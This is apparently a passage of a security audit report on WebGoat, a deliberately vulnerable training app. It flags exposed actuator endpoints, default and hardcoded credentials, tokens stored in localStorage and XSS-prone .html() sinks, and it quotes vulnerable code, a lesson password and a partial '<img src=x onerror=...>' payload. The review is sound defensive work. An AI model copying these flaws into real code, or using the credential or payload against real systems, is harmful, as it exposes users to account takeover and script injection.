No other issues found in this file: `loadUserByUsername` throws a generic, constant `"User not found"` message (no per-account-reason enumeration), and there is no injection, XSS, or open-redirect surface in the shown code.

## src/main/resources/application-webgoat.properties

### [HIGH] Actuator `env` and `configprops` endpoints exposed to the web
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Exposing the `env` and `configprops` actuator endpoints over the web publishes the application's full merged environment — including secret properties such as `server.ssl.key-store-password`, `spring.security.oauth2.client.registration.github.client-secret`, and any `WEBGOAT_*` env-var overrides — to anyone who can reach the actuator path (there is no auth requirement pinned in this file). A network-adjacent attacker can pull these values and reuse the database/keystore/OAuth credentials. Only `health` (and ideally a minimal subset) should be exposed, and `env`/`configprops` should not be.

### [MEDIUM] Hardcoded default SSL keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The default for the TLS keystore password is the literal string `password`. If `WEBGOAT_KEYSTORE_PASSWORD` is unset (the default), the store is protected by a publicly known credential, so an attacker who can reach the keystore (e.g., via a path/file disclosure or an error dumping environment config) can extract or replace the private key. Defaults should be absent or generated, not a static well-known value.

### [LOW] SSL disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: TLS is off unless explicitly enabled, so the default configuration serves the web application (including authenticated pages and mail endpoints) over plain HTTP on a loopback/LAN port. Anything reachable beyond loopback can be observed or tampered with in transit. Default should be `true` (with a valid, non-default keystore) rather than opt-out.

### [LOW] Stack traces returned in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: `always` causes exception stack traces (package names, file paths, internal class/parameter details) to be embedded in error responses. Attackers can use this to map the internal codebase and configuration and chain further attacks. Traces should be omitted (`never`) or limited (`on-param`) outside of local builds.

### [LOW] Health endpoint leaks internals via `show-details=always`
- **File**: `src/main/resources/application-webgoat.properties:81`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
```
- **Explanation**: `always` makes the public `health` endpoint disclose the detailed status of every health indicator (e.g., database connectivity, sub-component messages) to unauthenticated callers. That details the deployment's internals and is unnecessary once `health` is (deliberately) exposed; `never` (or `when_authorized`) should be used.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: A real-looking password (`bm5nhSkxCXZkKRy4`) for the `Jerry` account is embedded in a JavaScript file served to every client. Anyone who loads the page (or views source / downloads the JS) can read the credential and authenticate as that user. Client-side JS is fully readable by anyone with the page, so this is equivalent to publishing the password. Credentials must never be shipped to the browser; the user should supply the password interactively and it should be sent over TLS only, never hardcoded.

### [MEDIUM] Authentication tokens insecurely stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in `localStorage`, which is readable and writable by any JavaScript running on the origin (including any third-party/injected script). Any XSS on the page can exfiltrate both tokens and be replayed against the API, including the refresh token that can mint new access tokens. Short-lived httpOnly, Secure cookies (or in-memory storage) would reduce this exposure; at minimum the refresh token should not be stored alongside the access token where client-side script can read it.

Note: the refresh flow itself is broken — `.success` references undefined variables `apiToken` and `refreshToken` (lines 38–39) and line 28 reads a misspelled key `refreshToken` — but this is a functional defect, not an exploitable vulnerability, so it is not listed as a finding.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] Unsanitized HTML insertion of server-returned feedback and output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)

},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: `feedback` and `output` come from the attack endpoint's JSON response and are rendered via `.html()` without any sanitization. These fields are precisely where the server reflects the user's attack payload / attack result back (that is the data the lesson presents to the user). Any markup contained in the response — e.g. `<img src=x onerror=...>` — is written directly into the live DOM and executed. `removeSlashesFromJSON()` only strips backslashes and `polyglot.t()` does not encode or sanitize its argument (it passes the string through as a translation key/value). An attacker who can influence what the server echoes in these fields (reflected payloads, error messages, custom endpoints whose output is untrusted) can execute arbitrary JavaScript in the app context, with full access to the page and any tokens in scope.

### [HIGH] Unsanitized insertion of raw error response body
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:156`
- **CWE**: CWE-79
- **Evidence**:
```js
onErrorResponse: function (data, b, c) {
    console.error(data);
	if (data.status == 403) {
		this.renderFeedback(data.responseText);
	}
    ...
},
```
- **Explanation**: On a 403 response, the raw `responseText` (an attacker-influenceable server response body) is passed to `renderFeedback()` and written into the DOM via `.html()`. If the error page/body reflects any user-controlled content (e.g. the reflected payload from a blocked attack, or a custom endpoint error message), arbitrary HTML/JS executes. This is the same sink as the success path, reached through a different, easily triggered 403 branch.

### [MEDIUM] Lesson content inserted as raw HTML from model
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```js
render: function () {
    this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The `content` attribute from the lesson model is inserted verbatim as HTML. Although the lesson markup is normally server-authored, any value reaching this field that is assembled from attacker-influenced data (e.g. a lesson/assignment payload built from user-supplied parameters) is parsed as live HTML. Because this is the outer container for all lesson content, markup injected here is executed in the page context immediately at render time. No sanitizer or allowlist is applied.
